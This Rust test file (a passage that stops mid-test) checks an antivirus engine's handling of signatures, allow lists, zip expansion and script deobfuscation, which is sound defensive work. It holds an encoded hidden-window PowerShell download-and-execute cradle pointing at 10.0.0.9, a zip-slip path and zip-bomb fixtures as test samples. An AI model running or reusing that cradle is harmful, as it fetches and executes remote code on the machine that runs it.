//! 编排层端到端测试：真实字节进、`Detection` 出，逐条对上 §7.10 的档位语义。
//!
//! 容器用例自己手写 zip 结构（不借助外部打包工具）—— "引擎认为的 zip 布局"与"实际字节"
//! 之间不留第三个实现替我背书，错了也只可能错在我这边。

use r6_engine::scan::{Context, Engine, EngineConfig, LayerMask, ScanError};
use r6_hash::{crc32, sha256};
use r6_sig::{AllowList, AllowRule, AnchorDb, HashEntry, HashVerdict, Literal, SigSet};
use r6_types::verdict::{ActionTier, Layer, Verdict};
use r6_types::EvidenceKind;
use std::process::Command;

const TROJAN: &str = "Trojan:Win32/Pipeline.A";
const RANSOM: &str = "Ransom:Win32/Pipeline.B";

// ————————————————————————————— 造样本 —————————————————————————————

fn u16le(v: u16) -> [u8; 2] {
    v.to_le_bytes()
}
fn u32le(v: u32) -> [u8; 4] {
    v.to_le_bytes()
}

/// 按指定压缩方式造 zip（method=0 是 stored，成员数据可就地展开）。
fn make_zip(entries: &[(&str, &[u8], u16)]) -> Vec<u8> {
    let sized: Vec<ZEnt> = entries
        .iter()
        .map(|(n, d, m)| ZEnt {
            name: n,
            stored: d,
            method: *m,
            uncomp: d.len() as u64,
            crc: crc32(d),
        })
        .collect();
    zip_raw(&sized)
}

/// 直接控制"落地字节 / 解压后长度 / CRC"的构造器：deflate 成员必须存压缩字节，
/// 而目录项里声明的是明文长度与明文 CRC，两者不同。
struct ZEnt<'a> {
    name: &'a str,
    stored: &'a [u8],
    method: u16,
    uncomp: u64,
    crc: u32,
}

fn zip_raw(entries: &[ZEnt<'_>]) -> Vec<u8> {
    let mut out = Vec::new();
    let mut central = Vec::new();
    for e in entries {
        let nb = e.name.as_bytes();
        let offset = out.len() as u32;
        out.extend_from_slice(b"PK\x03\x04");
        out.extend_from_slice(&u16le(20)); // version needed
        out.extend_from_slice(&u16le(0)); // flags
        out.extend_from_slice(&u16le(e.method));
        out.extend_from_slice(&u16le(0)); // time
        out.extend_from_slice(&u16le(0)); // date
        out.extend_from_slice(&u32le(e.crc));
        out.extend_from_slice(&u32le(e.stored.len() as u32)); // compressed size
        out.extend_from_slice(&u32le(e.uncomp as u32)); // uncompressed size
        out.extend_from_slice(&u16le(nb.len() as u16));
        out.extend_from_slice(&u16le(0)); // extra len
        out.extend_from_slice(nb);
        out.extend_from_slice(e.stored);

        central.extend_from_slice(b"PK\x01\x02");
        central.extend_from_slice(&u16le(20)); // version made by
        central.extend_from_slice(&u16le(20)); // version needed
        central.extend_from_slice(&u16le(0)); // flags
        central.extend_from_slice(&u16le(e.method));
        central.extend_from_slice(&u16le(0)); // time
        central.extend_from_slice(&u16le(0)); // date
        central.extend_from_slice(&u32le(e.crc));
        central.extend_from_slice(&u32le(e.stored.len() as u32));
        central.extend_from_slice(&u32le(e.uncomp as u32));
        central.extend_from_slice(&u16le(nb.len() as u16));
        central.extend_from_slice(&u16le(0)); // extra
        central.extend_from_slice(&u16le(0)); // comment
        central.extend_from_slice(&u16le(0)); // disk start
        central.extend_from_slice(&u16le(0)); // internal attrs
        central.extend_from_slice(&u32le(0)); // external attrs
        central.extend_from_slice(&u32le(offset));
        central.extend_from_slice(nb);
    }
    let cd_offset = out.len() as u32;
    out.extend_from_slice(&central);
    let cd_size = out.len() as u32 - cd_offset;
    out.extend_from_slice(b"PK\x05\x06");
    out.extend_from_slice(&u16le(0));
    out.extend_from_slice(&u16le(0));
    out.extend_from_slice(&u16le(entries.len() as u16));
    out.extend_from_slice(&u16le(entries.len() as u16));
    out.extend_from_slice(&u32le(cd_size));
    out.extend_from_slice(&u32le(cd_offset));
    out.extend_from_slice(&u16le(0));
    out
}

fn stored_zip(items: &[(&str, &[u8])]) -> Vec<u8> {
    let converted: Vec<(&str, &[u8], u16)> = items.iter().map(|(n, d)| (*n, *d, 0u16)).collect();
    make_zip(&converted)
}

fn literal(id: u32, pat: &[u8], name: &str, weight: u16) -> Literal {
    Literal {
        id,
        pattern: pat.to_vec(),
        nocase: true,
        name: name.into(),
        weight,
        rule_version: 1,
    }
}

fn hash_entry(bytes: &[u8], verdict: HashVerdict, name: &str, weight: u16) -> HashEntry {
    HashEntry {
        sha256: sha256(bytes),
        verdict,
        name: name.into(),
        weight,
    }
}

fn allow_by_hash(bytes: &[u8], reason: &str) -> AllowList {
    let mut allow = AllowList::default();
    allow.add(AllowRule {
        sha256: Some(sha256(bytes)),
        signer_prefix: None,
        path_class: None,
        reason: reason.into(),
        not_after: 0,
    });
    allow
}

/// 组装引擎：字面串规则 + S1 哈希库 + S7 白名单。
fn engine(lits: Vec<Literal>, hashes: Vec<HashEntry>, allow: AllowList) -> Engine {
    engine_with(lits, hashes, allow, EngineConfig::default())
}

fn engine_with(
    lits: Vec<Literal>,
    hashes: Vec<HashEntry>,
    allow: AllowList,
    cfg: EngineConfig,
) -> Engine {
    let mut set = SigSet::new();
    for h in hashes {
        set.hashes.insert(h);
    }
    for l in lits {
        set.literals.insert(l).expect("测试规则必须合法");
    }
    set.allow = allow;
    Engine::new(set.finish(), cfg).expect("阈值配置必须自洽")
}

fn ctx<'a>(signers: &'a [&'a str], path_class: Option<&'a str>) -> Context<'a> {
    Context {
        signers,
        path_class,
        now: 1_000,
        seq: 7,
        ts_ms: 1_700_000_000_000,
        publisher_trust: r6_engine::scan::PublisherTrust::Unknown,
    }
}

fn clean_pe() -> Vec<u8> {
    r6_pe::synthetic_pe_for_test()
}

// ————————————————————————————— 基本路径 —————————————————————————————

#[test]
fn clean_pe_with_empty_database_is_not_blocked() {
    let e = engine(vec![], vec![], AllowList::default());
    let bytes = clean_pe();
    let r = e.scan(&bytes, &ctx(&[], None)).expect("扫描不应失败");
    assert_eq!(r.root.kind, r6_filemagic::Kind::Pe);
    assert!(
        r.root.fused.tier <= ActionTier::Record,
        "干净合成 PE 拿到了处置档：{:?} score={}",
        r.root.fused.tier,
        r.root.fused.score.value()
    );
    assert!(!r.root.fused.definitive.contains(&Layer::Signature));
    assert!(!r.detection.verdict.is_malicious());
    assert_eq!(r.detection.tier, r.root.fused.tier);
    assert_eq!(r.detection.seq, 7);
    assert_eq!(
        r.detection.content,
        r6_engine::scan::EngineConfig::default().content
    );
}

#[test]
fn scan_is_reproducible_bit_for_bit() {
    let e = engine(
        vec![
            literal(1, b"beacon", TROJAN, 200),
            literal(2, b"crypt", TROJAN, 700),
        ],
        vec![],
        AllowList::default(),
    );
    let bytes = stored_zip(&[("a.exe", b"has BEACON and Crypt inside".as_slice())]);
    let a = e.scan(&bytes, &ctx(&[], None)).unwrap();
    let b = e.scan(&bytes, &ctx(&[], None)).unwrap();
    assert_eq!(a, b, "同一输入必须给出同一判决（§7.10 回溯重放的前提）");
}

// ————————————————————————————— S1 —————————————————————————————

#[test]
fn known_malicious_hash_blocks_and_names_the_family() {
    let bytes = clean_pe();
    let e = engine(
        vec![],
        vec![hash_entry(&bytes, HashVerdict::Malicious, RANSOM, 1000)],
        AllowList::default(),
    );
    let r = e.scan(&bytes, &ctx(&[], None)).unwrap();
    assert_eq!(r.detection.tier, ActionTier::Block);
    match &r.detection.verdict {
        Verdict::Malicious { name, score } => {
            assert_eq!(name, RANSOM);
            assert_eq!(score.value(), 1000);
        }
        other => panic!("精确哈希命中必须判恶意：{other:?}"),
    }
    assert!(!r.detection.evidence.is_empty());
    assert_eq!(r.detection.layer, Layer::Signature);
}

#[test]
fn known_benign_hash_without_hits_is_not_malicious() {
    let bytes = clean_pe();
    let e = engine(
        vec![],
        vec![hash_entry(&bytes, HashVerdict::Benign, "PUA:Win32/Ok", 0)],
        AllowList::default(),
    );
    let r = e.scan(&bytes, &ctx(&[], None)).unwrap();
    assert_eq!(r.detection.tier, ActionTier::Allow);
    assert_eq!(
        r.detection.verdict,
        Verdict::Benign,
        "精确级良性哈希应压过结构启发的抖动"
    );
    assert!(!r.detection.verdict.is_malicious());
}

// ————————————————————————————— S2 权重档位 —————————————————————————————

#[test]
fn weak_rules_alone_cannot_block_no_matter_how_many() {
    let lits: Vec<Literal> = (0..30)
        .map(|i| literal(i + 1, format!("tok{i}").as_bytes(), TROJAN, 300))
        .collect();
    let e = engine(lits, vec![], AllowList::default());
    let data = b"tok0 tok1 tok2 tok3 tok4 tok5 tok6".to_vec();
    let r = e.scan(&data, &ctx(&[], None)).unwrap();
    assert!(
        r.root.fused.tier <= ActionTier::Prompt,
        "弱规则堆出了阻断档：{}",
        r.root.fused.tier
    );
    assert!(r.root.fused.score.value() <= 400);
    assert!(!r.detection.verdict.is_malicious());
}

#[test]
fn strong_rule_blocks_but_stays_out_of_contain() {
    let e = engine(
        vec![literal(1, b"evil-payload-marker", TROJAN, 600)],
        vec![],
        AllowList::default(),
    );
    let r = e
        .scan(b"xx evil-payload-marker yy", &ctx(&[], None))
        .unwrap();
    assert_eq!(r.detection.tier, ActionTier::Block);
    assert_eq!(r.detection.layer, Layer::Signature);
    // 单一层（S1 与 S2 同属 L2）不足以升级到应急遏制
    assert_eq!(r.root.fused.definitive, vec![Layer::Signature]);
}

// ————————————————————————————— S7 白名单边界 —————————————————————————————

#[test]
fn allow_list_damps_weak_hits_but_keeps_strong_ones() {
    let weak_bytes = b"weak-token only".to_vec();
    let e = engine(
        vec![literal(1, b"weak-token", TROJAN, 400)],
        vec![],
        allow_by_hash(&weak_bytes, "self-built corpus"),
    );
    let r = e.scan(&weak_bytes, &ctx(&[], None)).unwrap();
    assert_eq!(r.root.fused.score.value(), 100, "白名单未压制弱命中");
    assert!(r.root.fused.needs_review, "压制过的判决必须进复核队列");
    assert_eq!(r.detection.tier, ActionTier::Record);
    assert!(
        matches!(r.detection.verdict, Verdict::Suspicious(_)),
        "S7 是策略性放行，只压分数、不改写结论：{:?}",
        r.detection.verdict
    );

    let strong = b"weak-token evil-payload-marker".to_vec();
    let e2 = engine(
        vec![
            literal(1, b"weak-token", TROJAN, 400),
            literal(2, b"evil-payload-marker", RANSOM, 900),
        ],
        vec![],
        allow_by_hash(&strong, "签名有效但被改"),
    );
    let r2 = e2.scan(&strong, &ctx(&[], None)).unwrap();
    assert_eq!(r2.detection.tier, ActionTier::Block, "白名单掩盖了强特征");
    assert_eq!(r2.detection.verdict.score().value(), 900);
    assert!(r2.root.fused.needs_review);
}

// ————————————————————————————— 容器两跳 —————————————————————————————

#[test]
fn member_hit_blocks_the_outer_container_and_records_the_path() {
    let inner = b"this carries evil-payload-marker bytes".to_vec();
    let zip = stored_zip(&[("bin/tool.exe", &inner[..])]);
    let e = engine(
        vec![literal(1, b"evil-payload-marker", TROJAN, 700)],
        vec![],
        AllowList::default(),
    );
    let r = e.scan(&zip, &ctx(&[], None)).unwrap();
    assert_eq!(
        r.members.len(),
        1,
        "stored 成员应被展开：{:?}",
        r.root.notes
    );
    assert_eq!(r.members[0].label, "bin/tool.exe");
    assert_eq!(r.detection.tier, ActionTier::Block);
    let paths: Vec<&str> = r
        .detection
        .evidence
        .iter()
        .filter_map(|e| match &e.kind {
            EvidenceKind::ContainerMember { path } => Some(path.as_str()),
            _ => None,
        })
        .collect();
    assert_eq!(paths, vec!["bin/tool.exe"], "判决必须说清结论来自哪个成员");
}

#[test]
fn member_does_not_inherit_the_hosts_allow_identity() {
    // 外层带签名主体、命中 S7；成员自己带弱特征。
    // 若成员继承了 signer/path_class，它也会被压制 —— 那就是"合法安装包给载荷发白名单"。
    let inner = b"member carries weak-token here".to_vec();
    let zip = stored_zip(&[("payload.bin", &inner[..])]);
    let mut allow = AllowList::default();
    allow.add(AllowRule {
        sha256: None,
        signer_prefix: Some("CN=Vendor".into()),
        path_class: None,
        reason: "vendor signature".into(),
        not_after: 0,
    });
    let e = engine(vec![literal(1, b"weak-token", TROJAN, 400)], vec![], allow);
    let r = e
        .scan(&zip, &ctx(&["CN=Vendor Ltd", "CN=Vendor OEM"], None))
        .unwrap();
    assert!(r.root.fused.damped, "外层带签名却未被白名单压制");
    let member = r
        .members
        .iter()
        .find(|m| m.label == "payload.bin")
        .expect("成员应被展开");
    assert!(
        !member.fused.damped && member.fused.score.value() > 100,
        "成员继承了外层的放行身份：score={} damped={}",
        member.fused.score.value(),
        member.fused.damped
    );
}

#[test]
fn zip_slip_is_flagged_but_stays_below_blocking() {
    let inner = b"harmless content".to_vec();
    let zip = stored_zip(&[("../windows/system32/evil.dll", &inner[..])]);
    let e = engine(vec![], vec![], AllowList::default());
    let r = e.scan(&zip, &ctx(&[], None)).unwrap();
    assert_eq!(
        r.root.fused.score.value(),
        r6_engine::scan::W_PATH_TRAVERSAL
    );
    assert!(r.root.fused.tier <= ActionTier::Prompt);
    assert!(!r.detection.verdict.is_malicious());
}

#[test]
fn unsupported_compression_methods_are_recorded_not_silently_dropped() {
    let zip = make_zip(&[
        ("bz.bin", b"not-really-bzip2".as_slice(), 12),
        ("ok.bin", b"plain stored body".as_slice(), 0),
    ]);
    let e = engine(
        vec![literal(1, b"plain stored", TROJAN, 400)],
        vec![],
        AllowList::default(),
    );
    let r = e.scan(&zip, &ctx(&[], None)).unwrap();
    assert_eq!(r.members.len(), 1, "只应展开 stored 成员");
    assert!(
        r.root.notes.iter().any(|n| n.contains("不支持")),
        "不支持的压缩方式没有记账：{:?}",
        r.root.notes
    );
}

/// zlib fixture 来自 `r6-inflate` 的外部 oracle 语料：压缩流由 CPython 生成，
/// 因此"引擎能展开真实压缩成员"这件事不是我自证的。
fn zlib_fixture(name: &str) -> Vec<u8> {
    let path = std::path::PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .join("..")
        .join("r6-inflate")
        .join("tests/fixtures")
        .join(name)
        .join("stream.deflate");
    std::fs::read(&path).unwrap_or_else(|e| panic!("缺 fixture {}：{e}", path.display()))
}

const TEXT_SMALL_PLAIN: &[u8] = b"hello world hello world hello ring6 ring6";

#[test]
fn deflate_member_is_expanded_and_its_content_decides_the_verdict() {
    let stream = zlib_fixture("text_small");
    assert_eq!(stream.len(), 23, "fixture 码流长度变了，测试前提失效");
    let zip = zip_raw(&[
        ZEnt {
            name: "note.txt",
            stored: &stream,
            method: 8,
            uncomp: TEXT_SMALL_PLAIN.len() as u64,
            crc: crc32(TEXT_SMALL_PLAIN),
        },
        ZEnt {
            name: "readme.txt",
            stored: b"nothing to see".as_slice(),
            method: 0,
            uncomp: 14,
            crc: crc32(b"nothing to see"),
        },
    ]);
    // 明文里的 "ring6" 在压缩流里不连续存在：只有真正解开才可能命中
    let e = engine(
        vec![literal(1, b"ring6", TROJAN, 700)],
        vec![],
        AllowList::default(),
    );
    let r = e.scan(&zip, &ctx(&[], None)).unwrap();
    let member = r
        .members
        .iter()
        .find(|m| m.label == "note.txt")
        .unwrap_or_else(|| panic!("deflate 成员未展开：{:?}", r.root.notes));
    assert_eq!(member.kind, r6_filemagic::Kind::Text);
    assert_eq!(member.fused.score.value(), 700);
    assert_eq!(r.detection.tier, ActionTier::Block);
    assert!(r
        .detection
        .evidence
        .iter()
        .any(|e| matches!(&e.kind, EvidenceKind::ContainerMember { path } if path == "note.txt")));
}

#[test]
fn deflate_crc_mismatch_is_bookkept_but_still_judged() {
    let stream = zlib_fixture("text_small");
    let zip = zip_raw(&[ZEnt {
        name: "note.txt",
        stored: &stream,
        method: 8,
        uncomp: TEXT_SMALL_PLAIN.len() as u64,
        crc: 0xDEAD_BEEF, // 与明文实际 CRC 不符
    }]);
    let e = engine(
        vec![literal(1, b"ring6", TROJAN, 700)],
        vec![],
        AllowList::default(),
    );
    let r = e.scan(&zip, &ctx(&[], None)).unwrap();
    assert_eq!(r.members.len(), 1);
    assert!(
        r.root.notes.iter().any(|n| n.contains("CRC")),
        "内容 CRC 不符却没有记账：{:?}",
        r.root.notes
    );
    // CRC 不符不改变判决（内容才是依据），但必须留下痕迹
    assert_eq!(r.detection.tier, ActionTier::Block);
}

#[test]
fn zip_bomb_member_is_stopped_at_the_member_limit() {
    // 8 MB 零压成 8 KB：成员限额必须把解压量挡住，而不是先把明文拉进内存
    let stream = zlib_fixture("bomb_8m_zeros");
    let zip = zip_raw(&[ZEnt {
        name: "big.bin",
        stored: &stream,
        method: 8,
        uncomp: 8 * 1024 * 1024,
        crc: crc32(&vec![0u8; 4096]), // 故意不匹配，只关心限额行为
    }]);
    let cfg = EngineConfig {
        max_member_bytes: 1 << 20,
        ..Default::default()
    };
    let e = engine_with(
        vec![literal(1, b"ring6", TROJAN, 700)],
        vec![],
        AllowList::default(),
        cfg,
    );
    let r = e.scan(&zip, &ctx(&[], None)).unwrap();
    assert!(
        r.members.iter().all(|m| m.label != "big.bin"),
        "超限炸弹成员被展开进判决面了"
    );
    assert!(
        r.root
            .notes
            .iter()
            .any(|n| n.contains("解压失败") && n.contains("上限")),
        "炸弹被拦下却没有记账：{:?}",
        r.root.notes
    );
    assert_eq!(r.detection.tier, ActionTier::Allow);
}

#[test]
fn total_expanded_budget_stops_a_many_member_bomb() {
    // 单项上限管得住"一个大成员"，管不住"很多个刚好不超限的成员"：
    // 2048 × 16 MiB = 32 GiB，一份 64 MiB 的输入就能按约 500 倍放大。
    // 预算 16 MiB、每个成员 8 MiB ⇒ 只允许展开 2 个；第 3 个连解压都不该发生。
    let stream = zlib_fixture("bomb_8m_zeros");
    let names = ["bomb1.bin", "bomb2.bin", "bomb3.bin", "bomb4.bin"];
    let entries: Vec<ZEnt> = names
        .iter()
        .map(|n| ZEnt {
            name: n,
            stored: &stream,
            method: 8,
            uncomp: 8 * 1024 * 1024,
            crc: 0,
        })
        .collect();
    let zip = zip_raw(&entries);
    let cfg = EngineConfig {
        max_total_expanded_bytes: 16 * 1024 * 1024,
        ..Default::default()
    };
    let e = engine_with(vec![], vec![], AllowList::default(), cfg);
    let r = e.scan(&zip, &ctx(&[], None)).unwrap();
    let labels: Vec<&str> = r.members.iter().map(|m| m.label.as_str()).collect();
    assert_eq!(
        labels,
        vec!["bomb1.bin", "bomb2.bin"],
        "预算 16 MiB、成员 8 MiB：只允许展开前 2 个，实得 {labels:?}"
    );
    assert!(
        r.root
            .notes
            .iter()
            .any(|n| n.contains("展开字节预算") && n.contains("已用尽")),
        "预算拦下后续成员却没有记账：{:?}",
        r.root.notes
    );
}

#[test]
fn stored_members_are_budgeted_too_not_just_deflate() {
    // stored 成员不经过 inflate：预算必须按"入账字节"算，而不是挂在解压器上。
    let big = vec![0u8; 1 << 20];
    let zip = stored_zip(&[
        ("a.bin", &big[..]),
        ("b.bin", &big[..]),
        ("c.bin", &big[..]),
    ]);
    let cfg = EngineConfig {
        max_total_expanded_bytes: 2 << 20,
        ..Default::default()
    };
    let e = engine_with(vec![], vec![], AllowList::default(), cfg);
    let r = e.scan(&zip, &ctx(&[], None)).unwrap();
    let labels: Vec<&str> = r.members.iter().map(|m| m.label.as_str()).collect();
    assert_eq!(labels, vec!["a.bin", "b.bin"], "实得 {labels:?}");
    assert!(
        r.root.notes.iter().any(|n| n.contains("展开字节预算")),
        "stored 成员绕过了预算：{:?}",
        r.root.notes
    );
}

#[test]
fn the_inflate_limit_is_the_remaining_budget_not_the_member_limit() {
    // 前两件 200000 字节用完 400000，剩 100000；第三件要 200000：
    // 正确行为是**解压到 100000 就停**（不是先解出 200000 再由账本拒绝）。
    // 记账行里的上限数字就是剩余预算 —— 它把"挂了哪把锁"写在输出上。
    let stream = zlib_fixture("zeros_200k");
    let names = ["z1.bin", "z2.bin", "z3.bin"];
    let entries: Vec<ZEnt> = names
        .iter()
        .map(|n| ZEnt {
            name: n,
            stored: &stream,
            method: 8,
            uncomp: 200_000,
            crc: 0,
        })
        .collect();
    let zip = zip_raw(&entries);
    let cfg = EngineConfig {
        max_total_expanded_bytes: 500_000,
        ..Default::default()
    };
    let e = engine_with(vec![], vec![], AllowList::default(), cfg);
    let r = e.scan(&zip, &ctx(&[], None)).unwrap();
    let labels: Vec<&str> = r.members.iter().map(|m| m.label.as_str()).collect();
    assert_eq!(labels, vec!["z1.bin", "z2.bin"], "实得 {labels:?}");
    let said = r.root.notes.join("\n");
    assert!(
        said.contains("z3.bin 解压失败") && said.contains("100000"),
        "第三件应在解压阶段停在剩余预算 100000 上，实际记账：{:?}",
        r.root.notes
    );
    assert!(
        !said.contains("超过剩余展开预算"),
        "解压器没拦住、让账本兜了底：{:?}",
        r.root.notes
    );
}

/// 与 `MAX_EMU_STRUCT_SCORE < prompt_min` 同一种写法：把"预算必须真的更严"写成不变量。
/// 如果哪天有人把预算调到 ≥ 乘积，这条会红 —— 那等于把第二把尺子撤掉却留着它的名字。
#[test]
fn the_expansion_budget_is_pinned_stricter_than_members_times_member_limit() {
    let c = EngineConfig::default();
    assert!(
        c.max_total_expanded_bytes > c.max_member_bytes,
        "预算比单项上限还小：任何成员都进不来"
    );
    assert!(
        c.max_total_expanded_bytes < c.max_total_members * c.max_member_bytes,
        "预算没有比 成员数×单项上限 更严，等于没有第二把尺子"
    );
}

#[test]
fn expansion_and_structural_checks_do_not_depend_on_the_signature_database() {
    // 空特征库 + 关掉 L2，都不得让 zip-slip 检查消失：
    // 让"内容通道空缺"悄悄降低保护面，正是 I1 要避免的反面。
    let zip = stored_zip(&[("../windows/system32/evil.dll", b"body".as_slice())]);
    let e = engine(vec![], vec![], AllowList::default());
    let r = e.scan(&zip, &ctx(&[], None)).unwrap();
    assert_eq!(r.members.len(), 1, "空特征库就不展开了：{:?}", r.root.notes);
    assert_eq!(
        r.root.fused.score.value(),
        r6_engine::scan::W_PATH_TRAVERSAL
    );

    let cfg = EngineConfig {
        enabled: LayerMask::all().turned(Layer::Signature, false),
        ..Default::default()
    };
    let e2 = engine_with(vec![], vec![], AllowList::default(), cfg);
    let r2 = e2.scan(&zip, &ctx(&[], None)).unwrap();
    assert_eq!(
        r2.root.fused.score.value(),
        r6_engine::scan::W_PATH_TRAVERSAL,
        "L2 关停把 L0 的结构检查也带走了"
    );
}

// ————————————————————————————— 脚本/文档（L9 静态部分）—————————————————————————————

/// PowerShell `-enc` 的 payload（UTF-16LE 的 base64），由 CPython `base64` 生成，
/// 明文是 `IEX (New-Object Net.WebClient).DownloadString('http://10.0.0.9/a.ps1')`。
const PS_ENC: &str = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQAwAC4AMAAuADAALgA5AC8AYQAuAHAAcwAxACcAKQA=";

#[test]
fn rule_matches_the_decoded_payload_not_the_obfuscated_bytes() {
    let script = format!("powershell.exe -nop -w hidden -enc {PS_ENC}\n");
    // 规则里的字面串只存在于**解码后**的明文里；原始字节里根本没有它
    assert!(!script.contains("DownloadString"));
    let e = engine(
        vec![literal(1, b"DownloadString", TROJAN, 700)],
        vec![],
        AllowList::default(),
    );
    let r = e.scan(script.as_bytes(), &ctx(&[], None)).unwrap();
    // 引擎拿不到文件名，所以识别只能靠内容：这段会被认成 text 而不是 ps1。
    // 去混淆的判据因此是"内容像文本"，不是"L0 猜对了脚本类型"（见 scan.rs 的注释）。
    assert!(matches!(
        r.root.kind,
        r6_filemagic::Kind::Text | r6_filemagic::Kind::ScriptPs
    ));
    assert_eq!(
        r.detection.tier,
        ActionTier::Block,
        "解码后的命中没有参与判决：{:?} notes={:?}",
        r.detection.verdict,
        r.root.notes
    );
    let notes: Vec<&str> = r
        .detection
        .evidence
        .iter()
        .filter_map(|e| e.note.as_deref())
        .collect();
    assert!(
        notes.iter().any(|n| n.contains("解码后明文")),
        "证据必须说清命中打在解码后的字节上：{notes:?}"
    );
}

/// v2 条件规则也要走解码层（M5-3b）：与字面串那条路求值面一致，
/// 否则打包/混淆样本上"规则不命中"与"这段内容不存在"分不开。
#[test]
fn a_v2_rule_hits_the_decoded_layer_of_an_encoded_script() {
    let script = format!("powershell.exe -nop -w hidden -enc {PS_ENC}\n");
    // 规则的两条字符串都只存在于**解码后**的明文里
    assert!(!script.contains("DownloadString") && !script.contains("New-Object"));
    let mut set = SigSet::new();
    let n = set
        .load_rules_v2(
            "rule enc_downloader {\n\
                 meta:\n\
                     weight = 700\n\
                 strings:\n\
                     $a = \"DownloadString\"\n\
                     $b = \"New-Object\"\n\
                 condition:\n\
                     #a >= 1 and #b >= 1\n\
             }\n",
        )
        .expect("测试规则必须能装载");
    assert_eq!(n, 1);
    let e = Engine::new(
        set.finish(),
        EngineConfig {
            rules_mode: r6_engine::scan::RulesMode::Enforce,
            ..Default::default()
        },
    )
    .expect("配置必须自洽");
    let r = e
        .scan(script.as_bytes(), &ctx(&[], None))
        .expect("扫描不应失败");
    assert_eq!(
        r.detection.tier,
        ActionTier::Block,
        "解码层上的规则命中没有参与判决：{:?} notes={:?}",
        r.detection.verdict,
        r.root.notes
    );
    let rule_notes: Vec<String> = r
        .detection
        .evidence
        .iter()
        .filter(|e| matches!(e.kind, EvidenceKind::RuleHit { .. }))
        .filter_map(|e| e.note.clone())
        .collect();
    assert!(
        rule_notes.iter().any(|n| n.contains("解码后明文")),
        "证据必须说清命中打在解码层上：{rule_notes:?}"
    );
    // 同一条规则跨面只计一次：原文里没有它，解码层里命中一次 ⇒ 证据恰好一条
    assert_eq!(rule_notes.len(), 1, "{rule_notes:?}");
}

#[test]
fn obfuscation_alone_never_blocks() {
    // 同一段编码命令，但没有任何规则命中：混淆本身只值一条概率级贡献
    let script = format!("powershell.exe -nop -w hidden -enc {PS_ENC}\n");
    let e = engine(vec![], vec![], AllowList::default());
    let r = e.scan(script.as_bytes(), &ctx(&[], None)).unwrap();
    assert!(
        r.root.fused.tier <= ActionTier::Prompt,
        "混淆单独进了处置档：{} score={}",
        r.root.fused.tier,
        r.root.fused.score.value()
    );
    assert!(r.root.fused.indicative.contains(&Layer::Specialized));
    assert!(!r.detection.verdict.is_malicious());
}

#[test]
fn decoded_and_raw_hits_of_the_same_rule_are_counted_once() {
    // tokA 同时出现在原文与解码后的明文里，tokB 只在明文里。
    // 去重按规则 id：同一条规则命中两次不该比命中一次更毒（否则混淆就是刷分手段）。
    let cmd = "run tokA then tokB now";
    let mut u16le = Vec::new();
    for u in cmd.encode_utf16() {
        u16le.extend_from_slice(&u.to_le_bytes());
    }
    // 测试侧独立编码（不复用被测解码器）
    const T: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut b64 = String::new();
    for chunk in u16le.chunks(3) {
        let b0 = chunk[0] as u32;
        let b1 = *chunk.get(1).unwrap_or(&0) as u32;
        let b2 = *chunk.get(2).unwrap_or(&0) as u32;
        let n = (b0 << 16) | (b1 << 8) | b2;
        b64.push(T[(n >> 18) as usize & 63] as char);
        b64.push(T[(n >> 12) as usize & 63] as char);
        b64.push(if chunk.len() > 1 {
            T[(n >> 6) as usize & 63] as char
        } else {
            '='
        });
        b64.push(if chunk.len() > 2 {
            T[n as usize & 63] as char
        } else {
            '='
        });
    }
    let script = format!("Write-Host tokA; powershell -enc {b64}\n");
    let e = engine(
        vec![
            literal(1, b"tokA", TROJAN, 300),
            literal(2, b"tokB", TROJAN, 300),
        ],
        vec![],
        AllowList::default(),
    );
    let r = e.scan(script.as_bytes(), &ctx(&[], None)).unwrap();
    let literal_evidence = r
        .detection
        .evidence
        .iter()
        .filter(|e| matches!(e.kind, EvidenceKind::Literal { .. }))
        .count();
    assert_eq!(
        literal_evidence,
        2,
        "同一条规则被算了两次（应有 tokA 原文 + tokB 明文两条）：{}",
        r.detection
            .evidence
            .iter()
            .filter_map(|e| e.note.as_deref())
            .collect::<Vec<_>>()
            .join(" | ")
    );
}

#[test]
fn ordinary_scripts_are_not_flagged_as_obfuscated() {
    let benign = r#"function Format-Date($d) {
    $months = @("Jan","Feb","Mar","Apr","May","Jun")
    return "$($months[$d.Month-1]) $($d.Day), $($d.Year)"
}
# chrome 与 chronos 都含 "chr"，不该被当成 Chr() 链
$chrome = 1; $chronos = 2
Format-Date (Get-Date)
"#;
    let e = engine(vec![], vec![], AllowList::default());
    let r = e.scan(benign.as_bytes(), &ctx(&[], None)).unwrap();
    assert_eq!(
        r.root.fused.score.value(),
        0,
        "良性脚本被算成混淆：{} notes={:?}",
        r.root.fused.score.value(),
        r.root.notes
    );
    assert_eq!(r.detection.tier, ActionTier::Allow);
}

#[test]
fn killing_l9_stops_deobfuscation_but_not_l2() {
    let script = format!("powershell.exe -nop -w hidden -enc {PS_ENC}\n");
    let cfg = EngineConfig {
        enabled: LayerMask::all().turned(Layer::Specialized, false),
        ..Default::default()
    };
    let e = engine_with(
        vec![literal(1, b"DownloadString", TROJAN, 700)],
        vec![],
        AllowList::default(),
        cfg,
    );
    let r = e.scan(script.as_bytes(), &ctx(&[], None)).unwrap();
    assert_eq!(
        r.detection.tier,
        ActionTier::Allow,
        "L9 关停后仍在解码并命中：{:?}",
        r.detection.evidence
    );
    assert!(!r.root.fused.indicative.contains(&Layer::Specialized));
}

// ————————————————————————————— 层开关与上限 —————————————————————————————

#[test]
fn signature_layer_can_be_killed_independently() {
    let bytes = b"xx evil-payload-marker yy".to_vec();
    let cfg = EngineConfig {
        enabled: LayerMask::all().turned(Layer::Signature, false),
        ..Default::default()
    };
    let e = engine_with(
        vec![literal(1, b"evil-payload-marker", TROJAN, 900)],
        vec![],
        AllowList::default(),
        cfg,
    );
    let r = e.scan(&bytes, &ctx(&[], None)).unwrap();
    assert_eq!(r.detection.tier, ActionTier::Allow, "kill switch 没生效");
    assert!(r.root.notes.iter().any(|n| n.contains("关停")));
}

#[test]
fn oversized_input_is_refused_not_truncated() {
    let cfg = EngineConfig {
        max_file_bytes: 16,
        ..Default::default()
    };
    let e = engine_with(
        vec![literal(1, b"evil", TROJAN, 900)],
        vec![],
        AllowList::default(),
        cfg,
    );
